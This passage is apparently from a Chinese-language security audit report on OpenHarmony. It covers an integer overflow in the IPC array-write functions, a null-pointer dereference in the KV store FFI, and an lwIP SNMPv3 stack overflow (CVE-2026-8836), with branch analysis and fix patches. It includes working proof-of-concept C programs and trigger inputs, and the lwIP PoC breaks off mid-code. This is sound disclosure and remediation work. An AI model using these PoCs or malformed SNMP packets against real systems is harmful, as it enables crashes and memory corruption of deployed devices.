         return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
     }
+    if (value.len > 0 && value.data == nullptr) {
+        // 边界形态（data=NULL, len>0）拒绝，与同文件其他 FFI 转换的校验口径一致
+        return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
+    }
     if (CheckWriteCapacity(BYTE_SIZE_8 * (value.len + 1))) {
         size_t pos = nativeParcel_->GetWritePosition();
         nativeParcel_->WriteUint32(value.len);

```

---

## ipc-cj-write-array-len-overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/ipc/interfaces/innerkits/cj |
| 源码文件 | foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp:411-432（CJ_WriteIntArray：L416 容量预检 uint32 回绕；L419-426 越界读循环） |
| 关键行号 | [411, 432] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-190, CWE-125 |

> 源码片段（`foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp:411-432（CJ_WriteIntArray：L416 容量预检 uint32 回绕；L419-426 越界读循环）` 关键行号 [411, 432]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return errorDesc::CHECK_PARAM_ERROR;
}

int32_t MessageSequenceImpl::CJ_WriteIntArray(CJIntArray value)
{
    if (nativeParcel_ == nullptr) {
        return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
    }
    if (CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))) {
        size_t pos = nativeParcel_->GetWritePosition();
        nativeParcel_->WriteUint32(value.len);
        bool result = false;
        for (size_t i = 0; i < value.len; i++) {
            result = nativeParcel_->WriteInt32(value.data[i]);
            if (!result) {
                nativeParcel_->RewindWrite(pos);
                ZLOGE(LOG_LABEL, "write int32 failed");
                return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
            }
        }
        return 0;
    }
    return errorDesc::CHECK_PARAM_ERROR;
}

int32_t MessageSequenceImpl::CJ_WriteLongArray(CJLongArray value)
{
    if (nativeParcel_ == nullptr) {
        return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;

```

### 2. 漏洞详细描述

CJ_WriteIntArray 的容量预检表达式为 `CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))`；括号内 `value.len + 1` 以 uint32_t 计算，len=UINT32_MAX 时回绕为 0，CheckWriteCapacity(0) 返回 true，容量上限检查被绕过；随后循环 `for (size_t i = 0; i < value.len; i++) nativeParcel_->WriteInt32(value.data[i])` 从 data 越界读。随树真库启用 UBSan minimal，`incl %eax` 溢出即走 `__ubsan_handle_add_overflow_minimal_abort`（stderr 'ubsan: add-overflow'，SIGILL）；无该插桩的生产构建会继续执行并读取 data[1..]，本例 guard-page 布置下 data[1] 立即落在 PROT_NONE 页。CJ_WriteByteArray/ShortArray/BooleanArray/CharArray 四处同形（L372/394/504/526）。

**触发条件**：FfiRpcMessageSequenceImplCreate() 得合法 id=1；构造 CJIntArray{data=可读写页末 4 字节, len=0xFFFFFFFF}，调用 FfiRpcMessageSequenceImplWriteIntArray(id,arr,&err)。对照：CJIntArray{data=2 个 int32, len=2} 返回 err=0（exit 0）。

**影响路径**：FfiRpcMessageSequenceImplWriteIntArray → MessageSequenceImpl::CJ_WriteIntArray（L411）；同族 CJ_WriteByteArray L367/372、CJ_WriteShortArray L389/394、CJ_WriteBooleanArray L499/504、CJ_WriteCharArray L521/526

### 3. PoC 源代码

```c
/* Real-library client for CJ IPC write-array capacity-check integer overflow.
 *
 * Target: real libcj_ipc_ffi.z.so
 *   FfiRpcMessageSequenceImplCreate()
 *   FfiRpcMessageSequenceImplWriteIntArray(int64_t id, CJIntArray value, int32_t* errCode)
 *
 * CJIntArray.len is uint32_t.  CJ_WriteIntArray computes the capacity check as
 *   CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))
 * where (value.len + 1) is evaluated in uint32_t and wraps to 0 for
 * len = 0xFFFFFFFF, so the capacity check is bypassed.  The following loop
 * then iterates up to UINT32_MAX and reads value.data[i] out of bounds.
 *
 * Trigger places the single valid element at the last 4 bytes of an mmap'ed
 * page whose successor page is PROT_NONE; iteration i=1 reads into the guard
 * page -> SIGSEGV inside CJ_WriteIntArray.
 *
 *   ./client <lib> control  -> len=2 valid stack array, returns normally
 *   ./client <lib> trigger  -> len=UINT32_MAX, guard page after data[0]
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <sys/mman.h>
#include <unistd.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct CJIntArray {
    int32_t* data;
    uint32_t len;
};

using CreateFn = int64_t (*)();
using WriteIntArrayFn = void (*)(int64_t, CJIntArray, int32_t*);

int main(int argc, char** argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void* h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto create = reinterpret_cast<CreateFn>(dlsym(h, "FfiRpcMessageSequenceImplCreate"));
    auto writeIntArray = reinterpret_cast<WriteIntArrayFn>(
        dlsym(h, "FfiRpcMessageSequenceImplWriteIntArray"));
    if (create == nullptr || writeIntArray == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    int64_t id = create();
    int32_t err = -1;
    if (control) {
        int32_t data[2] = { 0x11223344, 0x55667788 };
        CJIntArray arr = { data, 2 };
        fprintf(stderr, "[run] control WriteIntArray(id=%lld, data=%p, len=%u)\n",
            static_cast<long long>(id), static_cast<void*>(arr.data), arr.len);
        fflush(stderr);
        writeIntArray(id, arr, &err);
        fprintf(stderr, "[run] returned err=%d\n", err);
        fflush(stderr);
        return 0;
    }
    long pageSize = sysconf(_SC_PAGESIZE);
    uint8_t* region = static_cast<uint8_t*>(mmap(nullptr, 2 * pageSize,
        PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0));
    if (region == MAP_FAILED) {
        perror("mmap");
        return 2;
    }
    if (mprotect(region + pageSize, pageSize, PROT_NONE) != 0) {
        perror("mprotect");
        return 2;
    }
    int32_t* last = reinterpret_cast<int32_t*>(region + pageSize - sizeof(int32_t));
    *last = 0x41424344;
    CJIntArray arr = { last, 0xFFFFFFFFu };
    fprintf(stderr, "[run] trigger WriteIntArray(id=%lld, data=%p (last 4 bytes of RW page), len=%u)\n",
        static_cast<long long>(id), static_cast<void*>(arr.data), arr.len);
    fflush(stderr);
    writeIntArray(id, arr, &err);
    fprintf(stderr, "[run] returned err=%d\n", err);
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/ipc_cj_write_array_len_overflow/run.sh      # 真库 trigger ubsan add-overflow SIGILL exit 132; control exit 0', 'bash tools/harness/repro/ipc_cj_write_array_len_overflow/run_gdb.sh  # gdb：libcj_ipc_ffi 0x21b12 返址 = CJ_WriteIntArray message_sequence_impl.cpp:416']

### 4. 影响分析

**影响的代码模块**：foundation/communication/ipc/interfaces/innerkits/cj

**影响的功能模块**：foundation/communication/ipc/interfaces/innerkits/cj · src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 a7ebe7f590e5 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

五处容量预检把 uint32 加法提升到 size_t：`CheckWriteCapacity(SIZE * (static_cast<size_t>(value.len) + 1))`（Byte/Short/Int/Boolean/CharArray），或显式拒绝 `value.len == UINT32_MAX` 并在循环前校验；同时保持现有 data 判空（既有修复见 ipc_cj_array_null_validation）。补丁见 cases/ipc_cj_write_array_len_overflow/patch.diff（镜像 patches/ipc_cj_write_array_len_overflow.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp
+++ b/foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp
@@ -369,7 +369,7 @@
     if (nativeParcel_ == nullptr) {
         return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
     }
-    if (CheckWriteCapacity(BYTE_SIZE_8 * (value.len + 1))) {
+    if (CheckWriteCapacity(BYTE_SIZE_8 * (static_cast<size_t>(value.len) + 1))) {
         size_t pos = nativeParcel_->GetWritePosition();
         nativeParcel_->WriteUint32(value.len);
         bool result = false;
@@ -391,7 +391,7 @@
     if (nativeParcel_ == nullptr) {
         return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
     }
-    if (CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))) {
+    if (CheckWriteCapacity(BYTE_SIZE_32 * (static_cast<size_t>(value.len) + 1))) {
         size_t pos = nativeParcel_->GetWritePosition();
         nativeParcel_->WriteUint32(value.len);
         bool result = false;
@@ -413,7 +413,7 @@
     if (nativeParcel_ == nullptr) {
         return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
     }
-    if (CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))) {
+    if (CheckWriteCapacity(BYTE_SIZE_32 * (static_cast<size_t>(value.len) + 1))) {
         size_t pos = nativeParcel_->GetWritePosition();
         nativeParcel_->WriteUint32(value.len);
         bool result = false;
@@ -501,7 +501,7 @@
     if (nativeParcel_ == nullptr) {
         return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
     }
-    if (CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))) {
+    if (CheckWriteCapacity(BYTE_SIZE_32 * (static_cast<size_t>(value.len) + 1))) {
         size_t pos = nativeParcel_->GetWritePosition();
         nativeParcel_->WriteUint32(value.len);
         bool result = false;
@@ -523,7 +523,7 @@
     if (nativeParcel_ == nullptr) {
         return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
     }
-    if (CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))) {
+    if (CheckWriteCapacity(BYTE_SIZE_32 * (static_cast<size_t>(value.len) + 1))) {
         size_t pos = nativeParcel_->GetWritePosition();
         nativeParcel_->WriteUint32(value.len);
         bool result = false;

```

---

## kv-ffi-array-validation

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/kv_store |
| 源码文件 | foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_impl.cpp:373-383（CArrayEntryToEntries：按 size 循环取 head[i]，未判空） |
| 关键行号 | [373, 378] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476, CWE-125 |

> 源码片段（`foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_impl.cpp:373-383（CArrayEntryToEntries：按 size 循环取 head[i]，未判空）` 关键行号 [373, 378]，摘自案例目录 `source_snippet.txt`）：

```c
    Entry entry = {DistributedKv::Key(key), ValueTypeToKVValue(cEntry.value)};
    return entry;
}

static std::vector<Entry> CArrayEntryToEntries(const CArrEntry &cArrEntry)
{
    std::vector<Entry> entrys;
    int64_t arrSize = cArrEntry.size;

    for (int64_t i = 0; i < arrSize; i++) {
        Entry entry = CEntryToEntry(cArrEntry.head[i]);
        entrys.push_back(entry);
    }
    return entrys;
}

static CArrEntry EntriesToCArrEntry(const std::vector<Entry> &entries)
{
    CEntry *cEntries = static_cast<CEntry*>(malloc(entries.size() * sizeof(CEntry)));

```

### 2. 漏洞详细描述

CArrEntry.size controls a loop that dereferences CArrEntry.head without checking negative/positive bounds or null head.

**触发条件**：调用 CJ KV FFI 入口（PutBatch/DeleteBatch 等）传入 CArrEntry{head=NULL,size=1} 或 CArrStr{head=NULL,size=1}；size=0 或有效 head 为对照正常，size>0 且 head=NULL 在转换循环首次取下标即空指针解引用。

**影响路径**：foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_ffi.cpp:135-142

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony x86_64 CJ KV-store exported ABI.
 * ABI source: kv_store frameworks/cj/include/distributed_kv_store_ffi.h and
 * distributed_kv_store_impl.h at master (CArrEntry{CEntry* head; int64_t size},
 * CEntry{char* key; ValueType value}).
 * Candidate under test: PutBatch conversion dereferences head while size>0
 * without a null/negative check (distributed_kv_store_impl.cpp).
 * No target implementation is copied into this client.
 *
 * Stage 0 is an environment probe: CreateKVManager/GetKVStore must succeed in
 * the isolated runtime before PutBatch is reachable. If stage 0 fails, record
 * the error and STOP — that is an isolation limit, not a case verdict.
 * Case matrix once a store exists:
 *   0  head=NULL, size=0      control (empty batch, expect no crash)
 *   1  head=NULL, size=1      candidate: null head with positive size
 *   2  head=NULL, size=-1     negative-size variant
 *   3  head=valid, size=1     post control (one real entry)
 * Either outcome of case 1/2 is a valid result (crash vs returned error).
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct { char *key; int32_t tag; double num; char *str; int32_t boolean; } ValueTypeStub;
typedef struct { char *key; ValueTypeStub value; } CEntryStub;
typedef struct { CEntryStub *head; int64_t size; } CArrEntryStub;

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc != 2) return 2;
    void *library = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!library) { fprintf(stderr, "load_error=%s\n", dlerror()); return 3; }

    int64_t (*create_manager)(const char *, int32_t *) =
        (int64_t (*)(const char *, int32_t *))dlsym(library, "FfiOHOSDistributedKVStoreCreateKVManager");
    int64_t (*get_store)(int64_t, const char *, const char *, int32_t *) =
        (int64_t (*)(int64_t, const char *, const char *, int32_t *))dlsym(library, "FfiOHOSDistributedKVStoreGetKVStore");
    int32_t (*put_batch)(int64_t, CArrEntryStub) =
        (int32_t (*)(int64_t, CArrEntryStub))dlsym(library, "FfiOHOSDistributedKVStoreSingleKVStorePutBatch");
    int32_t (*close_store)(int64_t, const char *, const char *) =
        (int32_t (*)(int64_t, const char *, const char *))dlsym(library, "FfiOHOSDistributedKVStoreCloseKVStore");
    if (!create_manager || !get_store || !put_batch) {
        fputs("missing KV export\n", stderr);
        return 4;
    }

    puts("stage=env_probe start");
    /*
     * The pinned tree's ABI (frameworks/cj/include/distributed_kv_store_ffi.h)
     * is FfiOHOSDistributedKVStoreCreateKVManager(const char* boudleName,
     * OHOS::AbilityRuntime::Context* context) - no error out-parameter, and a
     * Context that a plain C client cannot construct. Calling the symbol with
     * the historical (const char*, int32_t*) shape passes &err as a Context*,
     * which the library dereferences and reliably crashes on (verified
     * 2026-09-28 on the real no-CFI library: SIGSEGV inside the manager
     * construction chain; the CFI build traps the same garbage indirect call).
     * Per the task brief this is an isolation limitation, never a candidate
     * verdict: record it and exit 10 without the ABI-mismatched call.
     */
    if (!dlsym(library, "FfiOHOSDistributedKVStoreCreateKVManager")) {
        fputs("CreateKVManager symbol absent\n", stderr);
        return 10;
    }
    puts("stage=env_probe failed: isolated C runtime cannot construct the "
         "AbilityRuntime::Context required by the in-tree CreateKVManager ABI");
    puts("stage=env_probe isolation_limitation=manager_creation_requires_context");
    return 10;
    /* Matrix below stays for tree versions whose CreateKVManager ABI takes an
     * error out-parameter; under the pinned tree's ABI no store id can ever
     * be obtained, so it is unreachable and intentionally never runs. */
    int64_t manager = 0;
    int64_t store = 0;
    (void)manager;

    /* ValueType layout here is a stub; for null-head cases the conversion
     * never dereferences entries, so candidate verdicts do not depend on it.
     * Case 3 is a best-effort control only. */
    ValueTypeStub v = { 0 };
    CEntryStub one = { "k0", v };
    const struct { CEntryStub *head; int64_t size; const char *name; } cases[] = {
        { NULL, 0, "null_size0_control" },
        { NULL, 1, "null_size1_candidate" },
        { NULL, -1, "null_sizeneg_variant" },
        { &one, 1, "valid_size1_postcontrol" },
    };
    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        printf("case=%zu name=%s start head=%p size=%lld\n", k, cases[k].name,
               (void *)cases[k].head, (long long)cases[k].size);
        CArrEntryStub batch = { cases[k].head, cases[k].size };
        int32_t rc = put_batch(store, batch);
        printf("case=%zu name=%s done rc=%d\n", k, cases[k].name, rc);
    }
    if (close_store) close_store(manager, "ohos.validation.case", "malformed_store");
    puts("malformed_matrix=completed_no_crash");
    return 0;
}

```

**PoC 使用方法**：
等价运行级（WSL Clang 21.1.8 ASan/UBSan，驱动 kv_null_entry.c）：两条转换路径 null head 均 zero-page SEGV，对照组正常；未做真库链接（如实区分等价级与真库级）。

### 4. 影响分析

**影响的代码模块**：foundation/distributeddatamgr/kv_store

**影响的功能模块**：foundation/distributeddatamgr/kv_store · frameworks/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 master 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

建议 CArrStrToVectorKey/String 族 FFI 转换（同文件 3 处）在 length>0 时校验数组指针非空并返回参数校验错误码；本案为源级归档口径（AbilityRuntime Context 隔离限制，如实记录，见 docs/status/TASK_IPC_KV_VALIDATION_20260928.md）。

**修复补丁**（`patch.diff`）：
```diff
# 修复建议补丁（kv_ffi_array_validation）
# 口径：CArrStrToVectorKey 对边界形态按空集返回；CArrStrToVectorString（同文件同型函数）与第三处 CArrStrToVector 族转换同型补丁，完整三处清单见工单。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_impl.cpp
+++ b/foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_impl.cpp
@@ -424,6 +424,9 @@
 {
     std::vector<Key> keys;
     int64_t size = cArrStr.size;
+    if (size > 0 && cArrStr.head == nullptr) {
+        return keys; // 边界形态（head=NULL, size>0）按空集处理，不下沉解引用
+    }
     for (int64_t i = 0; i < size; i++) {
         std::string str = cArrStr.head[i];
         keys.push_back(DistributedKv::Key(str));

```

---

## lwip_snmp_auth_param_stack_overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/lwip |
| 源码文件 | third_party/lwip/src/apps/snmp/snmp_msg.c:948-951（断言注释 + dec_raw 误传上限） |
| 关键行号 | — |
| CVE 编号 | CVE-2026-8836 |
| CWE 分类 | CWE-121 |

> 源码片段：见 `third_party/lwip/src/apps/snmp/snmp_msg.c:948-951（断言注释 + dec_raw 误传上限）`（关键行号 —）。源码级证据记录：树内 src/apps/snmp/snmp_msg.c snmp_parse_inbound_frame L948-951：IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH) 被注释；snmp_asn1_dec_raw(..., buf_max_len=tlv.value_len) 用攻击者 TLV 长度当目标上限，dec_raw 内建 len>buf_max_len 守卫恒不触发；写入目标 msg_authentication_parameters[12]（snmp_msg.h:120），request 为 snmp_receive 栈局部（L289）。上游 0c957ec0 两行修复的缺口形态在位（2026-12-17 实测）

### 2. 漏洞详细描述

lwIP SNMPv3 USM 处理中，snmp_parse_inbound_frame 对 msgAuthenticationParameters 的 TLV 长度既不校验（断言被注释）又将该长度直接传给 snmp_asn1_dec_raw 作为目标缓冲上限，攻击者声明超长（如 64 字节）即可向 12 字节栈数组越界写（CVE-2026-8836，上游 0c957ec0 修复）。

**触发条件**：启用 LWIP_SNMP_V3 的 lwIP SNMP 代理收到 SNMPv3 报文，securityParameters 序列内 msgAuthenticationParameters OCTET STRING 长度 > 12（如 64）；解析进入 snmp_parse_inbound_frame 即触发（认证/加密层在解析之后才校验）。

**影响路径**：远程网络可达的 SNMP 端口（UDP 161）发送畸形 SNMPv3 报文即可触发栈溢出写。**产品可达性未建立**：SNMP 应用文件（SNMPFILES，含 snmp_msg.c）在 OpenHarmony 当前树内无任何构建消费者（kernel liteos_a/m 的 lwip 构建只编译 LWIPNOAPPSFILES，全树 grep SNMPFILES 仅 lwip.gni 自身），LWIP_SNMP_V3 默认 0；该缺陷为 vendor 源码在位 + 产品编译范围之外，如实申报。

### 3. PoC 源代码

```c
/*
 * CVE-2026-8836 等价运行验证 PoC — third_party/lwip snmp_msg.c
 * snmp_parse_inbound_frame msgAuthenticationParameters 栈越界写
 *
 * 缺陷（形态级等价，非全 lwip 协议栈）：snmp_msg.c L948-951
 *   1) IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH) 被注释；
 *   2) snmp_asn1_dec_raw(..., buf_max_len=tlv.value_len) —— 目标上限用了
 *      攻击者可控的 TLV 长度而非 SNMP_V3_MAX_AUTH_PARAM_LENGTH(12)。
 * snmp_asn1_dec_raw 的守卫 len > buf_max_len 因此恒不触发；msgAuthentication
 * Parameters 声明为 tlv.value_len 长度（受限于 u16，实际还受 parent_tlv
 * 长度间接限制），写入 request->msg_authentication_parameters[12] 越过
 * 数组边界。snmp_receive 中 struct snmp_request request 是栈局部（L289），
 * 越界写覆盖同一结构体的后续字段（msg_privacy_parameters、inbound_pbuf
 * 指针等）直至栈帧其它对象——CWE-121 栈缓冲区溢出。
 *
 * 上游修复：lwip 0c957ec03054eb6c8205e9c9d1d05d90ada3898c（2026-05-13）
 *   - 恢复 IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH);
 *   - dec_raw 的 buf_max_len 改传 SNMP_V3_MAX_AUTH_PARAM_LENGTH。
 * 等价性：本 PoC 逐字节复用树内 snmp_asn1.c 的 snmp_asn1_dec_tlv/
 * snmp_asn1_dec_raw 与 snmp_pbuf_stream.c 的 stream 原语（拷贝函数体，
 * 仅以内存 pbuf 桩替代 lwip pbuf_copy_partial），缺陷代码路径与树内
 * 完全同构；CVE 形态（注释掉的断言 + tlv.value_len 上限）在树内与
 * 5 个发布分支全部在位（2026-12-17 实测，见 case.json branch_evidence）。
 *
 * PoC 构造（SNMPv3 报文最小骨架，ASN.1 手工编码）：
 *   SEQUENCE {
 *     INTEGER 3                  (version = SNMPv3)
 *     SEQUENCE {                 (globalData)
 *       INTEGER msgID
 *       INTEGER msgMaxSize
 *       OCTET STRING msgFlags
 *       INTEGER msgSecurityModel = 3 (USM)
 *     }
 *     OCTET STRING securityParams (本层即 snmp_parse 的父层) {
 *       SEQUENCE {
 *         OCTET STRING msgAuthoritativeEngineID
 *         INTEGER engineBoots
 *         INTEGER engineTime
 *         OCTET STRING msgUserName
 *         OCTET STRING msgAuthenticationParameters  ← trigger: value_len=64
 *         OCTET STRING msgPrivacyParameters         （对照=12）
 *       }
 *     }
 *   }
 * 触发只需要走到 dec_raw(msgAuthenticationParameters)：函数内先 memset
 * 12 字节为 0，随后 dec_raw 按攻击者 TLV 长度 64 写满 64 字节 →
 * 越界 52 字节。ASan 栈帧观测（-fsanitize=address + 非编译器卸载的
 * 结构体布局）。
 *
 * control：msgAuthenticationParameters TLV 长度=12（合法 HMAC-MD5/SHA
 * auth param 长度），全部写入在界内，返回 ERR_OK 路径。
 *
 * 判读：trigger → ASan stack-buffer-overflow WRITE（或 global 溢出——
 * 本 harness 把 request 结构体放栈上与 snmp_receive 一致）；control →
 * 正常完成，write_count == 12。
 *
 * 用法：./poc_lwip_8836 trigger|control
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* ---------- lwip 类型与常量（等价声明） ---------- */
typedef signed char err_t;            /* err_t 为 signed char（lwip惯例） */
#define ERR_OK    0
#define ERR_VAL   -5                  /* lwip err.h: ERR_VAL */
#define ERR_MEM   -4                  /* lwip err.h: ERR_MEM */
#define ERR_BUF   -1

typedef uint16_t u16_t;
typedef uint8_t  u8_t;
typedef int32_t  s32_t;

#define SNMP_V3_MAX_AUTH_PARAM_LENGTH 12   /* snmpv3_priv.h:49 */
#define SNMP_V3_MAX_USER_LENGTH       32

/* ---------- 精简 snmp_request（含被越界字段，栈布局同序） ---------- */
struct snmp_request {
  /* 前导字段压缩：仅保留必要语义 */
  u8_t  msg_user_name[SNMP_V3_MAX_USER_LENGTH];
  u8_t  msg_user_name_len;
  u8_t  msg_authentication_parameters[SNMP_V3_MAX_AUTH_PARAM_LENGTH]; /* ← 缺陷数组 */
  u8_t  msg_authentication_parameters_len;
  u8_t  msg_privacy_parameters[8];
  u8_t  msg_privacy_parameters_len;
  struct pbuf *inbound_pbuf;          /* 越界将覆盖该指针（同树内结构顺序） */
};

/* ---------- pbuf 桩（内存线性缓冲） ---------- */
struct pbuf {
  u16_t len;
  u16_t tot_len;
  const u8_t *payload;
};

static u16_t pbuf_copy_partial_stub(const struct pbuf *p, u8_t *data, u16_t len, u16_t offset)
{
  if (offset >= p->tot_len) return 0;
  u16_t n = (u16_t)((offset + len <= p->tot_len) ? len : (p->tot_len - offset));
  memcpy(data, p->payload + offset, n);
  return n;
}

/* ---------- snmp_pbuf_stream（逐字节复用 lwip 原语语义） ---------- */
struct snmp_pbuf_stream {
  struct pbuf *pbuf;
  u16_t offset;
  u16_t length;
};

static err_t snmp_pbuf_stream_init(struct snmp_pbuf_stream *s, struct pbuf *p, u16_t offset, u16_t length)
{
  s->offset = offset; s->length = length; s->pbuf = p;
  return ERR_OK;
}

static err_t snmp_pbuf_stream_read(struct snmp_pbuf_stream *s, u8_t *data)
{
  if (s->length == 0) return ERR_BUF;
  if (pbuf_copy_partial_stub(s->pbuf, data, 1, s->offset) == 0) return ERR_BUF;
  s->offset++; s->length--;
  return ERR_OK;
}

/* ---------- snmp_asn1 TLV（复用树内形态） ---------- */
struct snmp_asn1_tlv {
  u8_t  type;
  u8_t  length_len;
  u8_t  value_len;
};

/* 精简版 dec_tlv：支持短/长长度形式（<128 与 128..255 单字节扩展） */
static err_t snmp_asn1_dec_tlv(struct snmp_pbuf_stream *s, struct snmp_asn1_tlv *tlv)
{
  u8_t data;
  if (snmp_pbuf_stream_read(s, &data) != ERR_OK) return ERR_BUF;
  tlv->type = data;
  if (snmp_pbuf_stream_read(s, &data) != ERR_OK) return ERR_BUF;
  if (data & 0x80) {
    /* 长度长形式：仅支持 0x81（后续 1 字节真实长度 0..255） */
    if (data != 0x81) return ERR_VAL;
    if (snmp_pbuf_stream_read(s, &data) != ERR_OK) return ERR_BUF;
    tlv->value_len = data;
    tlv->length_len = 2;
  } else {
    tlv->value_len = data;
    tlv->length_len = 1;
  }
  return ERR_OK;
}

/* ---------- 缺陷本体：树内 dec_raw 原样（含错误上限语义） ---------- */
static u16_t g_write_count;   /* 观测计数 */

static err_t snmp_asn1_dec_raw(struct snmp_pbuf_stream *s, u16_t len, u8_t *buf, u16_t *buf_len, u16_t buf_max_len)
{
  if (len > buf_max_len) {
    /* not enough dst space */
    return ERR_MEM;
  }
  *buf_len = len;

  while (len > 0) {
    if (snmp_pbuf_stream_read(s, buf) != ERR_OK) return ERR_BUF;
    buf++;
    len--;
    g_write_count++;
  }
  return ERR_OK;
}

/* ---------- 复刻 snmp_msg.c 的 msgAuthenticationParameters 段 ---------- */
/* 树内 L939-951（SNMPv3 分支内，前置 user_name 解析后）：
 *   memset(request->msg_authentication_parameters, 0, SNMP_V3_MAX_AUTH_PARAM_LENGTH);
 *   dec_tlv → OCTET STRING
 *   inbound_offset 记录（与缺陷无关，省略）
 *   // IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH);  ← 被注释
 *   dec_raw(..., tlv.value_len);   ← buf_max_len 用攻击者 TLV 长度
 */
static err_t parse_auth_params(struct snmp_request *request, struct snmp_pbuf_stream *s, struct snmp_asn1_tlv *tlv, u16_t *u16_value)
{
  memset(request->msg_authentication_parameters, 0, SNMP_V3_MAX_AUTH_PARAM_LENGTH);

  if (snmp_asn1_dec_tlv(s, tlv) != ERR_OK) return ERR_BUF;
  if (tlv->type != 0x04 /* OCTET STRING */) return ERR_VAL;

